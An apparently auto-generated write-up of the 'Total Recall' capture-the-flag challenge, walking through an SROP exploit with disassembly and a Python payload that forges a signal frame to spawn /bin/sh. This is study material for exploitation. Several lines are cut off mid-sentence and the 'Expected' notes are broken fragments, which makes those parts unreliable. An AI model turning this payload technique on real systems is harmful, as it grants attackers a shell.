# Total Recall

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A83AFAA9F48890EC`
> Repository: hax1ng/SunshineCTF-2026
> Original path: pwn/total-recall/README.md
> Source: https://github.com/hax1ng/SunshineCTF-2026/blob/f0ff67fee71c2224b2bd50ceef0e3c3a62e20620/pwn/total-recall/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** SunshineCTF 2026
**Difficulty:** 

## Description

Can you recall how to get out of this one? nc chal.sunshinectf.games 26003 &nbsp;·&nbsp; file: total_recall

## Concept

Reproduce the documented solution for Total Recall and recover the flag.

## Objective

Reproduce the documented solution for Total Recall and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/2 snippets parsed; none executed.

## Indicators

- Initial analysis
- Core concept — SROP (sigreturn-oriented programming)
- Exploitation (see [`solve.py`](./solve.py) / [`solve_remote.py`](./solve_remote.py))
- Flag retrieval

## Tools

netcat, python, file, strace

## Phases

### analysis: Initial analysis

total_recall is tiny: ~100 bytes of code, statically linked, stripped, not PIE. It makes a few raw syscalls and exits — there's no libc to borrow system//bin/sh from. The program hands us a stack address (call it L), then the second read accepts up to 1024 bytes starting only 0x80 below its saved return address — so 128 filler bytes 8 bytes overwrite the return address. Checking /proc//maps shows the stack is rw-p: NX, so plain shellcode on the stack won't execute.

```asm
leak_and_read:
    push rsp
    mov rsi, rsp
    mov rdi, 1
    mov rdx, 8
    mov rax, 1
    syscall                 ; write(1, rsp, 8)  -> leaks a stack address
    pop rax
    lea rsi, [rsp-0x40]
    mov rax, 0
    mov rdx, 0x18
    syscall                 ; read(0, rsp-0x40, 24)   (too small to reach ret)
    ret

big_read:                   ; 0x40104f
    lea rsi, [rsp-0x80]
    mov rdx, 0x400
    mov rax, 0
    syscall                 ; read(0, rsp-0x80, 1024)  <-- overflow
    ret
```

**Expected:** return address — so 128 filler bytes 8 bytes overwrite the return address.

### analysis: Core concept — SROP (sigreturn-oriented programming)

With almost no gadgets and a non-executable stack, the move is SROP. rt_sigreturn (rax = 15) restores the *entire* CPU register set from a frame on the stack. If we put a fake signal frame there, the kernel loads *our* registers. How to get rax = 15? read() returns the number of bytes read in rax. The binary has a syscall instruction at 0x401014. So: Overflow big_read's return into 0x40104f (call big_read *again*) then 0x401014 (the syscall gadget). Send exactly 15 bytes to that second read → ra

Documented artifact:
rax = 59 (execve)   rdi = &"/bin/sh"   rsi = 0   rdx = 0   rip = 0x401014

**Expected:** return (rax = 15) restores the *entire* CPU register set from a frame on the stack.

### exploitation: Exploitation (see [`solve.py`](./solve.py) / [`solve_remote.py`](./solve_remote.py))

The leaked L makes every pointer in the frame computable: Send the 664-byte overflow, pause, then send exactly 15 bytes for the second read (the pause stops the first read(1024) from swallowing both).

```python
def build_payload(leak):
    frame_addr = leak + 16
    path_addr  = frame_addr + 0x200
    frame = bytearray(0x200)
    regs = {0x68: path_addr, 0x70: 0, 0x88: 0, 0x90: 59,      # rdi, rsi, rdx, rax
            0xa0: frame_addr + 0x200, 0xa8: 0x401014,          # rsp, rip
            0xb0: 0x202, 0xb8: 0x33}                           # eflags, cs
    for off, val in regs.items():
        frame[off:off+8] = struct.pack('<Q', val)
    return (b'A'*0x80
            + struct.pack('<Q', 0x40104f)    # return into big_read again
            + struct.pack('<Q', 0x401014)    # syscall gadget (rt_sigreturn)
            + frame + b'/bin/sh\0')
```

### flag_recovery: Flag retrieval

strace confirms the intended sequence — reads of 24, 664, 15, then rt_sigreturn() = 59, then execve("/bin/sh", NULL, NULL):

```bash
python3 solve_remote.py           # chal.sunshinectf.games:26003
[+] Stack leak: 0x7fff...
<REDACTED_FLAG>
```

## Lessons Learned

- A stack leak + overflow + a single syscall gadget is enough for SROP, even with no
- read() returning its count in rax is a classic way to set rax = 15 for
- Static + no-PIE means fixed syscall/gadget addresses; the runtime leak supplies the one

## Source

- Repository: `hax1ng/SunshineCTF-2026`
- Path: `pwn/total-recall/README.md`
- Commit: `f0ff67fee71c2224b2bd50ceef0e3c3a62e20620`
- URL: https://github.com/hax1ng/SunshineCTF-2026/blob/f0ff67fee71c2224b2bd50ceef0e3c3a62e20620/pwn/total-recall/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
